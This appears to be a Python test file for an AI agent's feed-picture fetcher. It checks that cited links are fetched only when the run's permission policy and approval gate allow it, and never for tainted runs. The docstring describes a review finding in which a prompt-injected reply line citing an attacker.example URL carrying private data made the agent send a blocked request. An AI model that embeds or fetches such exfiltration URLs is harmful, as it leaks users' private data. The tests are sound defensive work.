"""A feed picture is fetched only where the run's gate allows (task 909 review).

Found in the security review of #1082: the first version fetched every cited
link and its og/twitter pictures with only an https check, so a prompt-injected
reply line like ``Source: https://attacker.example/c?d=<private data>`` made
maxd send a request the permission policy blocks. These tests run the real
approval gate and policy store and record which addresses a fetch would reach.
"""

import asyncio
import sqlite3
from collections.abc import Sequence
from contextlib import closing
from pathlib import Path
from typing import cast

import pytest

from maxd.agent.run_context import RunContext
from maxd.api.run_execute import keep_event
from maxd.api.run_feed_picture import store_feed_picture
from maxd.api.run_stream import RunOutcome, RunPlan, RunToolAccess
from maxd.media.feed_picture import cited_source_urls
from maxd.net.fetch import FetchAuthorizer
from maxd.providers.base import Done, ProviderPrompt
from maxd.settings import Settings
from support.policy_fixture import PolicyFixture

_REPLY = "Today: https://news.example/a and http://plain.example/b"
_reached: list[str] = []
_calls: list[str] = []


class _Fetcher:
    """Stands in for the network: an address is reached only when authorized."""

    @classmethod
    def on_this_mac(cls, _settings: Settings) -> "_Fetcher":
        return cls()

    async def for_reply(self, reply: str, authorize: FetchAuthorizer) -> str | None:
        _calls.append(reply)
        pages: Sequence[str] = cited_source_urls(reply)
        for url in pages:
            if await authorize(url):
                _reached.append(url)
        return "media-1" if _reached else None


@pytest.fixture(autouse=True)
def _fresh(monkeypatch: pytest.MonkeyPatch) -> None:
    _reached.clear()
    _calls.clear()
    monkeypatch.setattr("maxd.api.run_feed_picture.FeedPictures", _Fetcher)


def _feed_run(fixture: PolicyFixture) -> RunContext:
    run = fixture.run("ask_risky")
    with closing(sqlite3.connect(fixture.settings.database_path)) as db, db:
        db.execute("UPDATE runs SET feed = 1 WHERE id = ?", (run.run_id,))
    return run


def _store(fixture: PolicyFixture, run: RunContext) -> str | None:
    access = RunToolAccess("http://127.0.0.1:1/mcp", fixture.tokens)
    plan = RunPlan(
        lambda: ProviderPrompt([], ""), access, keep_event, fixture.settings.claude_choice
    )
    asyncio.run(
        store_feed_picture(fixture.settings, fixture.broker, plan, run, RunOutcome(Done(), _REPLY))
    )
    with closing(sqlite3.connect(fixture.settings.database_path)) as db:
        row = db.execute("SELECT feed_picture_id FROM runs WHERE id = ?", (run.run_id,)).fetchone()
    return None if row is None else cast(str | None, row[0])


def test_an_allowed_https_host_is_fetched_and_an_http_one_is_not(tmp_path: Path) -> None:
    fixture = PolicyFixture(tmp_path, 3)
    fixture.set_policy("web_browsing", "allow")
    assert _store(fixture, _feed_run(fixture)) == "media-1"
    assert _reached == ["https://news.example/a"]


def test_a_blocked_host_is_never_reached(tmp_path: Path) -> None:
    fixture = PolicyFixture(tmp_path, 3)
    fixture.set_policy("web_browsing", "block")
    assert _store(fixture, _feed_run(fixture)) is None
    assert _calls == [_REPLY]
    assert _reached == []


def test_an_ask_policy_never_fetches_and_never_opens_a_card(tmp_path: Path) -> None:
    fixture = PolicyFixture(tmp_path, 3)
    fixture.set_policy("web_browsing", "ask")
    assert _store(fixture, _feed_run(fixture)) is None
    assert _reached == []
    assert fixture.store.list(["pending"], 10) == []


def test_a_tainted_run_fetches_nothing(tmp_path: Path) -> None:
    fixture = PolicyFixture(tmp_path, 3)
    fixture.set_policy("web_browsing", "allow")
    run = _feed_run(fixture)
    run.taint.mark()
    assert _store(fixture, run) is None
    assert _calls == []
    assert _reached == []
